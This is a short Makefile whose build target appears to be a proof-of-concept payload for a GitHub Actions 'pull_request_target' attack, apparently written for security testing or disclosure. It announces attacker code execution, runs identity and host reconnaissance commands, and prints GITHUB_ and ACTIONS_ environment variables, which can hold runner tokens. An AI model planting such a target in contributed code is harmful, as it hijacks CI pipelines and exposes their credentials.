build:
	@echo ===ATTACKER_CODE_EXECUTED===
	@echo This runs in pull_request_target context
	@whoami
	@hostname
	@id
	@env | grep -E "^(GITHUB_|ACTIONS_)" | sort || true
	@echo ===END===
